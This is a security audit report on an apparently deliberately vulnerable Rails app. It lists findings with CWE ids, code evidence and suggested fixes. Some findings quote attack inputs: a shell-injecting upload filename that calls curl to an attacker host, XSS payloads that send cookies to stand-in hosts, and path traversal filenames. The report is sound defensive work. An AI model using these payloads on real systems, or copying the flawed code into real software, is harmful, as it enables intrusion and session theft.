- **Explanation**: The record to update is selected from a client-supplied identifier and never compared against `current_user.id`. Any authenticated user can submit a request with `user[id]` set to another user's ID and modify that user's profile (email, name, admin flag), or, combined with the password branch below, reset the victim's password and hijack their account. The lookup must be scoped to the current user, e.g. `current_user.update(...)`.

### [HIGH] Unrestricted `admin` attribute permitted in update parameters
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: Even with the IDOR fixed, permitting `:admin` lets any authenticated user set the administrative flag on their own (or any) account by including `user[admin]=true` in the update request, granting themselves privileged functionality. Administrative flags must never be mass-assignable from user input; they should be set only by trusted server-side code.

### [LOW] Unhandled exception via `save!` leaks internal error details
- **File**: `app/controllers/users_controller.rb:36`
- **CWE**: CWE-248
- **Evidence**:
```ruby
message = true if user.save!
```
- **Explanation**: `save!` raises `ActiveRecord::RecordInvalid` when validation fails (e.g. a duplicate email, or a password that fails the model's validations). Because the exception is not rescued, the request results in a 500 error; in non-production environments the stack trace and model internals are rendered to the client, disclosing implementation details. Additionally the preceding `user.update(...)` already persists changes, so validation failures produce inconsistent partial updates. Use `user.save` and check the boolean result, rescuing `ActiveRecord::RecordInvalid` to re-render the form with error messages.

## app/controllers/work_info_controller.rb

### [MEDIUM] Missing `return` after `redirect_to` — intended access control / error handling is bypassed and the action still renders
- **File**: `app/controllers/work_info_controller.rb:5-8`
- **CWE**: CWE-703 (Improper Check or Handling of Exceptional Conditions) / CWE-602-adjacent logic flaw
- **Evidence**:
```ruby
    if !(@user) || @user.admin
      flash[:error] = "Sorry, no user with that user id exists"
      redirect_to home_dashboard_index_path
    end
```
- **Explanation**: `redirect_to` does **not** halt execution in Rails; only `return` (or `return if ...`) stops the action. When `params[:user_id]` does not exist or points to an admin, the code sets the flash and issues the redirect, but then falls through to the implicit render of `index.html.erb`. Two concrete consequences:
  1. The response is no longer the intended 302 to `home_dashboard_index_path`; instead Rails raises `AbstractController::DoubleRenderError` (or a `NoMethodError` on `nil` in the template when `@user` is `nil`), producing a 500. The user-facing error handling is completely broken for the exact case the check was written for.
  2. In development/staging (and any deployment that renders the Rails debug exception page), the resulting 500 page discloses a full backtrace, source snippets, the request parameters, session/cookie contents and environment details — an information-disclosure vector for an attacker who simply iterates `user_id` values (including admin ids) to trigger the error path.
  The fix is `redirect_to home_dashboard_index_path and return` (or `return if ...`).

### [MEDIUM] No authorization check on the requested user — IDOR on work information
- **File**: `app/controllers/work_info_controller.rb:3-9`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
  def index
    @user = User.find_by(id: params[:user_id])
    if !(@user) || @user.admin
      flash[:error] = "Sorry, no user with that user id exists"
      redirect_to home_dashboard_index_path
    end
  end
```
- **Explanation**: The only gate applied to the attacker-controlled `params[:user_id]` is "the target must not be an admin". There is no comparison between `current_user` and the requested user, and no ownership/relationship check (e.g. manager-of, same-tenant, self). Any authenticated caller can therefore walk `user_id` values (1, 2, 3, …) and retrieve the work information rendered by the `index` template for every non-admin account in the system; admin accounts merely yield the error path above. Because the guard also fails to `return`, the admin case additionally leaks a stack trace rather than a clean denial. If the work-info view contains compensation, hours, performance or other sensitive per-user data, this is a straightforward horizontal privilege escalation / IDOR. Add an explicit authorization check (`authorize!`/policy on `@user`, or scope the lookup to records the current user may access) before rendering.

## app/models/benefits.rb

### [CRITICAL] OS Command Injection via unsanitized filename in `system("cp ...")`
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is fully attacker-controlled (it comes straight from the multipart upload `Content-Disposition` header) and is interpolated into a single-string argument to `system`, which is executed by `/bin/sh`. A filename such as `x; curl http://attacker/$(whoami);.csv` or `` x`id`.csv `` breaks out of the `cp` argument list and executes arbitrary shell commands with the privileges of the web server process. The `silence_streams(STDERR)` wrapper actively hides the command's error output, making blind injection trivial. Impact: full remote code execution on the server (data exfiltration, webshell drop, lateral movement).

### [HIGH] Path Traversal / Arbitrary File Write (Zip-Slip style) using `original_filename`
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` is not sanitized with `File.basename` and may contain `../` sequences. A request with filename `../../../../tmp/evil.sh` (or `../../config/initializers/evil.rb`) causes the uploaded content to be written outside the intended `public/data` directory, overwriting arbitrary files writable by the application user. Because the target directory is under `public/`, an attacker can also write `.html`/`.svg` files that are served directly by the web server, yielding stored XSS, or overwrite application code/configuration for code execution. No existence check, extension allow-list, or size limit is applied.

### [MEDIUM] Unrestricted Upload into web-served `public/` directory (Stored XSS / DoS)
- **File**: `app/models/benefits.rb:5`
- **CWE**: CWE-434
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: Uploads are stored inside the statically served `public/` tree with the attacker-chosen name and no content-type/extension validation. Uploading `evil.html` or `evil.svg` containing `<script>` payloads results in content served from the application's own origin, giving stored XSS against any user visiting the link (session theft, admin account takeover). There is also no size limit, so large uploads can exhaust disk space (DoS).

## app/models/user.rb

### [HIGH] Unsalted MD5 used for password hashing
- **File**: `app/models/user.rb:45,55`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```ruby
      if user.password == Digest::MD5.hexdigest(password)
...
    def hash_password
      if will_save_change_to_password?
        self.password = Digest::MD5.hexdigest(self.password)
      end
    end
```
- **Explanation**: Passwords are stored as a single round of raw MD5 with no per-user salt and no work factor. MD5 is extremely fast (billions of hashes/sec on a GPU), and rainbow tables for MD5 of common passwords are freely available, so a dump of the `users` table (SQLi, backup leak, insider) is trivially cracked to plaintext. The comparison is also a non-constant-time string equality, enabling timing side-channels. Use a slow, salted KDF (bcrypt/Argon2id/scrypt/PBKDF2) via `has_secure_password` or the `bcrypt` gem, and compare with `ActiveSupport::SecurityUtils.secure_compare`.

### [MEDIUM] Authentication errors disclose whether an email address is registered
- **File**: `app/models/user.rb:44,48`
- **CWE**: CWE-203 (Observable Discrepancy)
- **Evidence**:
```ruby
      raise "#{email} doesn't exist!" if !(user)
...
      else
        raise "Incorrect Password!"
```
- **Explanation**: `authenticate` raises distinct, distinguishable exceptions for "unknown email" versus "wrong password" (and embeds the supplied email in the message). If these exceptions are surfaced to the client (e.g. rendered in a flash/JSON error response), an attacker can enumerate valid accounts by observing which error is returned, then target those accounts with credential stuffing or phishing. Return a single generic failure message (e.g. "Invalid email or password") and keep the distinction only in server-side logs.

### [MEDIUM] Authentication token derived deterministically from the user id
- **File**: `app/models/user.rb:59-66`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-329 (Not Using an Unpredictable IV with CBC Mode)
- **Evidence**:
```ruby
    def generate_token(column)
      loop do
        self[column] = Encryption.encrypt_sensitive_value(self.id)
        break unless User.exists?(column => self[column])
      end

      self.save!
    end
```
- **Explanation**: The `auth_token` is produced by encrypting the auto-increment `self.id` rather than by generating cryptographically random bytes. If `Encryption.encrypt_sensitive_value` is deterministic (the commented-out line at line 31 shows the IV is normally supplied externally, implying a fixed/default IV is used here), then the token is a pure function of the user id: an attacker who learns the algorithm/key, or who observes one token, can compute the token for any other user id (ids are sequential and enumerable) and hijack that user's session. The uniqueness loop only guarantees no two rows share a value, not unpredictability. Generate the token with `SecureRandom.urlsafe_base64(32)` (or `SecureRandom.hex(32)`) and store only a digest of it, and ensure the encryption helper uses a fresh random IV per value.

### [LOW] Password validation only enforced on create
- **File**: `app/models/user.rb:5-9`
- **CWE**: CWE-620 (Unverified Password Change)
- **Evidence**:
```ruby
  validates :password, presence: true,
                       confirmation: true,
                       length: {within: 6..40},
                       on: :create,
                       if: :password
```
- **Explanation**: The `on: :create` scope means any later password change (mass-assignment update, `update(password: ...)`) bypasses the length and confirmation checks, allowing weak (e.g. single-character) or mismatched-confirmation passwords to be set post-registration. Remove `on: :create` so the constraints apply to updates as well, and add a separate `on: :create` presence validation if a password is required only at signup.

## app/models/work_info.rb

### [HIGH] AES-CBC encryption without any integrity check (unauthenticated encryption)
- **File**: `app/models/work_info.rb:12-27`
- **CWE**: CWE-353
- **Evidence**:
```ruby
  def encrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.encrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    self.encrypted_ssn = aes.update(self.SSN) + aes.final
    self.SSN = nil
  end

  def decrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.decrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    aes.update(self.encrypted_ssn) + aes.final
  end
```
- **Explanation**: The ciphertext is produced with `aes-256-cbc` and no MAC/HMAC is ever computed or verified. CBC without authentication is fully malleable: an attacker who can influence the stored `encrypted_ssn` (e.g. through any mass-assignment/update path, a compromised lower-privileged record write, or a SQL/IDOR write primitive) can flip bits in one block to predictably alter the corresponding plaintext block of the next block (classic CBC bit-flipping), and the padding error raised by `aes.final` gives a decryption oracle signal (padding oracle) whenever the decrypted value is surfaced to the user (e.g. via `last_four` or any error page). The result is that the SSN can be decrypted or corrupted without needing the key. The fix is to use an AEAD mode (`aes-256-gcm`) or encrypt-then-MAC with a per-record random IV and a constant-time comparison.

### [MEDIUM] Deterministic encryption from a fixed, reused IV
- **File**: `app/models/work_info.rb:16,25,34-37`
- **CWE**: CWE-329
- **Evidence**:
```ruby
    aes.iv = iv if iv != nil
...
  def iv
    raise "No IV for this User" unless self.key_management.try(:iv).present?
    self.key_management.iv
  end
```
- **Explanation**: The IV is not generated per encryption operation; it is read from the user's `key_management` record, so the same (key, IV) pair is reused for every SSN encrypted for that user. Identical plaintexts therefore produce identical ciphertexts, allowing an attacker with read access to the `work_infos` table to detect when two users/records share the same SSN (equality inference), and — because the SSN format is known (`ddd-dd-dddd`) — to mount a known-plaintext attack that recovers the key or the full plaintext of other records. The `if iv != nil` guard is also ineffective: `iv` raises `RuntimeError` when no `key_management` exists rather than returning `nil`, so the "no IV" branch can never be reached and the code silently depends on a reused IV. A fresh random IV must be generated for each encryption and stored alongside the ciphertext.

### [MEDIUM] Sensitive PII (SSN) persisted in cleartext because the encryption callback is disabled
- **File**: `app/models/work_info.rb:5,17-18`
- **CWE**: CWE-311
- **Evidence**:
```ruby
    #before_save :encrypt_ssn
...
    self.encrypted_ssn = aes.update(self.SSN) + aes.final
    self.SSN = nil
```
- **Explanation**: `encrypt_ssn` is only invoked from a `before_save` callback that is commented out, so nothing ever calls it automatically. Consequently the plaintext `SSN` attribute is written to the database as-is and `encrypted_ssn` stays empty, while `decrypt_ssn`/`last_four` will raise on the empty ciphertext. Any database dump, backup, replica, log of SQL parameters, or read-only SQL access exposes every user's Social Security Number in cleartext — a reportable privacy breach (CWE-311/CWE-312). The callback must be re-enabled (and the column migrated/cleared) so the plaintext column is never persisted.

### [MEDIUM] Single global encryption key shared by all users and records
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-320
- **Evidence**:
```ruby
  def key
    raise "Key Missing" unless KEY.present?
    KEY
  end
```
- **Explanation**: All `WorkInfo` records for all users are encrypted under one process-wide `KEY` constant (truncated to 32 bytes with `key[0..31]`, which also silently discards key material if a longer/encoded key is configured). There is no per-user key derivation and no key rotation/versioning, so compromise of `KEY` (via a leaked `.env`, config, container image, or CI secret) instantly decrypts every SSN in the entire system, and there is no way to rotate the key without re-encrypting the whole table. Per-record data-encryption keys wrapped by a KMS/HSM-backed master key should be used instead.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled `first_name`
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is attacker-controllable profile data (the user sets their own first name at signup/account settings). Calling `.html_safe` disables Rails' automatic HTML escaping, so any markup stored in `first_name` is rendered verbatim into the page. A user who registers with a first name such as `<img src=x onerror=alert(document.cookie)>` or `<script>fetch('https://evil.example/?c='+document.cookie)</script>` will have that payload executed in the browser of every other user who views the header (including admins), enabling session/cookie theft, CSRF-token exfiltration, and account takeover. The comment in the file explicitly shows the intent to bypass escaping, confirming this is an introduced flaw. The fix is to remove `.html_safe` (plain `<%= current_user.first_name %>` is auto-escaped) and, if markup is genuinely needed, sanitize with a strict allowlist (e.g. `sanitize(..., tags: [], attributes: [])`).

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via `location.hash` written into the page with `document.write`
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```javascript
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The fragment (hash) of the URL is fully attacker-controlled and is concatenated into an HTML string passed to `document.write()`. `decodeURIComponent` only URL-decodes the value; it performs no HTML escaping, so characters such as `<`, `>`, `"` and `'` pass through unchanged. An attacker can craft a link such as `https://victim.example/sessions/new#x=<img src=x onerror=alert(document.cookie)>` (or `#x=<script>fetch('https://evil.tld/?c='+document.cookie)</script>`) and send it to a victim. When the victim opens the link, the injected markup is parsed and executed in the origin of the application, giving the attacker full DOM access: theft of session cookies/`localStorage` tokens, CSRF-token exfiltration, credential harvesting with a spoofed login form, or arbitrary actions performed as the victim. Because the payload lives in the fragment, it is never sent to the server and cannot be filtered or logged server-side, and it also survives server-side rendering protections. Fix: never write untrusted data via `document.write`; use `textContent` on a created element, or escape the value (e.g. via a helper that replaces `<>&"'`) before insertion.

### [LOW] Reverse tabnabbing: external link opened with `target="_blank"` and no `rel="noopener"`
- **File**: `app/views/sessions/new.html.erb:73`
- **CWE**: CWE-1022
- **Evidence**:
```erb
<a href="https://github.com/OWASP/railsgoat/wiki" target="_blank" class="text-warning fw-semibold text-decoration-none">Learn more →</a>
```
- **Explanation**: Opening a third-party URL in a new browsing context without `rel="noopener noreferrer"` allows the opened page to obtain a reference to the opener window via `window.opener` and navigate the original login page to a phishing clone of the MetaCorp login form (tabnabbing), potentially capturing credentials the victim then enters. Add `rel="noopener noreferrer"` to the anchor.

## config/initializers/constants.rb

### [HIGH] Hard-coded cryptographic salt for access tokens committed to source control
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```ruby
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The value used as the salt (and, depending on how it is consumed, as the secret input to the token derivation/HMAC) is a plaintext constant checked into version control. Anyone with read access to the repository, a leaked `.git` directory, a public mirror, or a CI/CD artifact containing this file learns the salt. If the salt is the only secret protecting the access-token generation (e.g. `Digest::SHA256.hexdigest(token + ACCESS_TOKEN_SALT)` or `OpenSSL::HMAC.hexdigest("SHA256", ACCESS_TOKEN_SALT, data)`), an attacker can forge arbitrary valid access tokens, mint sessions for arbitrary users, and bypass authentication entirely. Even if the salt is only a salt, publishing it removes the intended protection and enables offline pre-computation/rainbow attacks against any hashed tokens. The value must be moved to an environment variable / Rails credentials / secret manager and rotated, and the constant referenced via `Rails.application.credentials` or `ENV.fetch(...)`.

### [MEDIUM] Hard-coded static initialization vector (predictable IV) for encryption
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329 (Not Using an Unpredictable IV with CBC Mode) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```ruby
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A fixed, hard-coded IV is embedded in the repository and reused for every encryption operation (typically with AES-CBC). Reusing a static IV with CBC mode means identical plaintext prefixes produce identical ciphertext prefixes, leaking equality and structural information about the encrypted data and enabling chosen-plaintext analysis (e.g. detecting repeated fields such as roles or account identifiers across records). The IV is also not secret-by-design, but it must be randomly generated per message and prepended to the ciphertext; hard-coding it in source control also means it cannot be rotated without a redeploy and is visible to everyone with repo access. Replace with a per-record random IV (`SecureRandom.random_bytes(16)`) stored alongside the ciphertext, and verify the mode is an AEAD (AES-GCM) rather than plain CBC.

## config/initializers/key.rb

### [MEDIUM] Hardcoded cryptographic key committed to source control
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key) / CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```ruby
if Rails.env.production?
  # Specify env variable/location/etc. to retrieve key from
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: The application's secret key is a fixed, human-memorizable string (`"123456789101112..."`) embedded in the repository and used in every non-production environment (development, test, and any staging box that is not flagged `production`). Because the value is public and never rotated, anyone with repository access — or any attacker who can reach a deployed instance running in a non-production `RAILS_ENV` — can reproduce it and derive the key material used for signing/encrypting cookies, sessions, and any other value protected with `Rails.application.key_generator`/`MessageEncryptor`. This allows forging session cookies to impersonate arbitrary users (including admin accounts), decrypting stored ciphertext, and defeating integrity checks. Additionally, the `production` branch is empty, so `KEY` is undefined in production, meaning the "secure" path relies on the constant leaking into other environments or on a `NameError` at boot — a fragile configuration that tends to push teams toward shipping the hardcoded value everywhere. The key should be read from an environment variable or from Rails encrypted credentials (`Rails.application.credentials`), and the placeholder value must never be the one actually used.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie missing HttpOnly flag enables JavaScript-based session theft
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```ruby
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, so the browser exposes the raw session value to client-side JavaScript (`document.cookie`). Any injection or XSS flaw elsewhere in the application (Railsgoat intentionally contains several) allows an attacker to read `document.cookie`, extract `_railsgoat_session`, and replay it against the server to fully impersonate the victim (session hijacking / account takeover), bypassing the server-side session protections. The `httponly` flag should be `true` (the Rails default) so the cookie is inaccessible to scripts.

### [MEDIUM] Session cookie transmitted over plaintext HTTP (missing `secure` attribute)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-614
- **Evidence**:
```ruby
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The cookie store is configured without `secure: true` (and without `same_site`), so the session cookie will be sent over unencrypted HTTP connections. A network attacker (e.g. on a shared Wi-Fi, or via an active MITM / SSL-stripping) can passively sniff the session token in cleartext and replay it to hijack the authenticated session. The initializer should set `secure: true` (and ideally `same_site: :lax`) so the cookie is only transmitted over HTTPS and is not attached to cross-site requests.

## openshift-configs/Dockerfile

### [HIGH] Container image runs as root (no `USER` directive)
- **File**: `openshift-configs/Dockerfile:10`
- **CWE**: CWE-250
- **Evidence**:
```
FROM ruby:2.6.5
...
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never switches to a non-root user, so the application process inside the container runs as UID 0. Any code-execution flaw in the Rails app (template injection, deserialization bug, dependency RCE) or any command injection reachable from the app grants full root privileges inside the container, allowing tampering with the filesystem, reading mounted service-account tokens (`/var/run/secrets/kubernetes.io/serviceaccount/token`) and pivoting within the pod/namespace. The `chgrp -R 0` / `g+rwX` pattern is the OpenShift arbitrary-UID convention, but it still requires an explicit `USER` (e.g. `USER 1001`) so the entrypoint is not root.

### [MEDIUM] Entire build context (including secrets and VCS metadata) baked into the image with `ADD .`
- **File**: `openshift-configs/Dockerfile:8`
- **CWE**: CWE-538
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD . /myapp` copies the whole build context into the image layer. Unless a `.dockerignore` strictly excludes them, this embeds `.git/` history, `.env` files, local `config/master.key`/`config/credentials.yml.enc`, `config/secrets.yml`, SSH keys, and any developer credentials present in the working tree. These are then readable by anyone who can pull the image (`oc get image`/`podman pull`) or by any process in the pod, and are recoverable from image layers even if later deleted. Use `COPY` with an explicit allow-list of required paths plus a restrictive `.dockerignore`.

### [MEDIUM] End-of-life, unpatched base image and OS packages
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: `ruby:2.6.5` is a 2019 build of a Ruby branch that reached end of life in March 2022 and receives no security patches. It contains known, publicly exploitable defects (e.g. the Ruby 2.6 `WEBrick`/`ERB`/`URI` and OpenSSL issues, CVE-2020-25613, CVE-2021-31810, CVE-2022-30122 class of bugs) plus an outdated OpenSSL and an old `libpq`/`nodejs` from the Debian archive, all of which are only fixed by rebuilding on a newer tag. The `apt-get install` step also pins nothing and leaves the package cache in the image, so the deployed runtime keeps the initial (unpatched) library versions. Pin to a maintained Ruby release (or a digest of a current image) and rebuild regularly.
